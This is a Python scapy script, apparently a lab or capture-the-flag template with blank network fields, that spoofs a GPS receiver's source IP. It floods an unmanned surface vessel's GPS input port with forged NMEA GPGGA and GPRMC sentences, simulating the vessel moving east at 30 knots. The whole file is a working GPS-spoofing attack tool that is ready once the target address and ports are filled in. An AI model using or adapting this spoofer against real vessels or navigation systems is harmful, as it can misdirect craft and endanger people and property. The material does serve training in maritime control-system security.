#!/usr/bin/env python3
from scapy.all import IP, UDP, Raw, conf
import time
import math
from datetime import datetime, timezone

# =============================
# CONFIGURATION
# =============================
# FILL IN THE BLANK SETTINGS BELOW WITH THE INFORMATION DISCOVERED
# Network settings
SRC_IP      = ""       # spoofed source IP (Tremble System)
DEST_IP     = ""    # Broadcast
DEST_PORT   =                  # USV GPS input port
SRC_PORT    =                 # arbitrary (DO NOT CHANGE)
INTERFACE   = "eth0"                # Network Interface value (Change if Needed)

# Motion / spoof settings
START_LAT   = 34.14135015                 # degrees
START_LON   = -77.867823                # degrees (West is negative)
SPEED_KNOTS = 30.0                 # spoofed speed over ground
COURSE_DEG  = 90.0                 # heading / course (0 = North, 90 = East)
UPDATE_HZ   = 10.0                  # packets per second (5 Hz)

# =============================
# NMEA helpers
# =============================

def nmea_checksum(sentence: str) -> str:
    """Compute NMEA 0183 checksum of the body (no $ or *)."""
    csum = 0
    for ch in sentence:
        csum ^= ord(ch)
    return f"{csum:02X}"

def decdeg_to_lat_str(lat: float):
    hemi = "N" if lat >= 0 else "S"
    lat_abs = abs(lat)
    deg = int(lat_abs)
    minutes = (lat_abs - deg) * 60.0
    return f"{deg:02d}{minutes:07.4f}", hemi

def decdeg_to_lon_str(lon: float):
    hemi = "E" if lon >= 0 else "W"
    lon_abs = abs(lon)
    deg = int(lon_abs)
    minutes = (lon_abs - deg) * 60.0
    return f"{deg:03d}{minutes:07.4f}", hemi

def build_gpgga(lat: float, lon: float, alt_m: float = 5.0) -> str:
    now = datetime.now(timezone.utc)
    t_str = now.strftime("%H%M%S")  # hhmmss

    lat_str, lat_hemi = decdeg_to_lat_str(lat)
    lon_str, lon_hemi = decdeg_to_lon_str(lon)

    fields = [
        "GPGGA",
        t_str,
        lat_str, lat_hemi,
        lon_str, lon_hemi,
        "1",        # fix quality
        "08",       # satellites
        "1.0",      # HDOP
        f"{alt_m:.1f}",
        "M",        # meters
        "0.0",
        "M",
        "",
        "",
    ]
    body = ",".join(fields)
    return f"${body}*{nmea_checksum(body)}"

def build_gprmc(lat: float, lon: float, sog_knots: float, cog_deg: float) -> str:
    now = datetime.now(timezone.utc)
    t_str = now.strftime("%H%M%S")   # hhmmss
    d_str = now.strftime("%d%m%y")   # ddmmyy

    lat_str, lat_hemi = decdeg_to_lat_str(lat)
    lon_str, lon_hemi = decdeg_to_lon_str(lon)

    fields = [
        "GPRMC",
        t_str,
        "A",                # status A = valid
        lat_str, lat_hemi,
        lon_str, lon_hemi,
        f"{sog_knots:.1f}", # speed over ground (knots)
        f"{cog_deg:.1f}",   # course over ground (degrees)
        d_str,
        "",                 # magnetic variation
        "",
    ]
    body = ",".join(fields)
    return f"${body}*{nmea_checksum(body)}"

# =============================
# Motion model (simple great-circle step)
# =============================

EARTH_RADIUS_M = 6371000.0

def step_position(lat_deg: float, lon_deg: float, speed_knots: float,
                  course_deg: float, dt_sec: float):
    """
    Move from (lat_deg, lon_deg) along course_deg at speed_knots
    for dt_sec seconds. Returns new (lat, lon) in degrees.
    """
    # distance travelled in meters
    dist_m = speed_knots * 1852.0 * dt_sec / 3600.0  # nm/hr -> m per dt

    if dist_m == 0:
        return lat_deg, lon_deg

    lat_rad = math.radians(lat_deg)
    lon_rad = math.radians(lon_deg)
    bearing = math.radians(course_deg)

    dr = dist_m / EARTH_RADIUS_M

    new_lat = math.asin(
        math.sin(lat_rad) * math.cos(dr) +
        math.cos(lat_rad) * math.sin(dr) * math.cos(bearing)
    )

    new_lon = lon_rad + math.atan2(
        math.sin(bearing) * math.sin(dr) * math.cos(lat_rad),
        math.cos(dr) - math.sin(lat_rad) * math.sin(new_lat)
    )

    return math.degrees(new_lat), ((math.degrees(new_lon) + 540) % 360) - 180

# =============================
# Main loop
# =============================

def main():
    dt = 1.0 / UPDATE_HZ
    lat = START_LAT
    lon = START_LON

    print("\n[+] High-velocity GPS spoofer starting")
    print(f"    Spoof IP: {SRC_IP}")
    print(f"    Dest:     {DEST_IP}:{DEST_PORT}")
    print(f"    Speed:    {SPEED_KNOTS} knots, Course: {COURSE_DEG}°")
    print(f"    Rate:     {UPDATE_HZ} Hz\n")

    # Use a raw L3 socket bound to the correct interface
    sock = conf.L3socket(iface=INTERFACE)

    try:
        while True:
            # Build NMEA sentences for current position
            gga = build_gpgga(lat, lon)
            rmc = build_gprmc(lat, lon, SPEED_KNOTS, COURSE_DEG)

            payload = gga + "\r\n" + rmc + "\r\n"
            print("Sending:")
            print(" ", gga)
            print(" ", rmc)

            pkt = (
                IP(src=SRC_IP, dst=DEST_IP) /
                UDP(sport=SRC_PORT, dport=DEST_PORT) /
                Raw(load=payload)
            )

            sock.send(pkt)

            # Step position forward at high velocity
            lat, lon = step_position(lat, lon, SPEED_KNOTS, COURSE_DEG, dt)

            time.sleep(dt)

    except KeyboardInterrupt:
        print("\n[+] Spoofer stopped.")

if __name__ == "__main__":
    main()
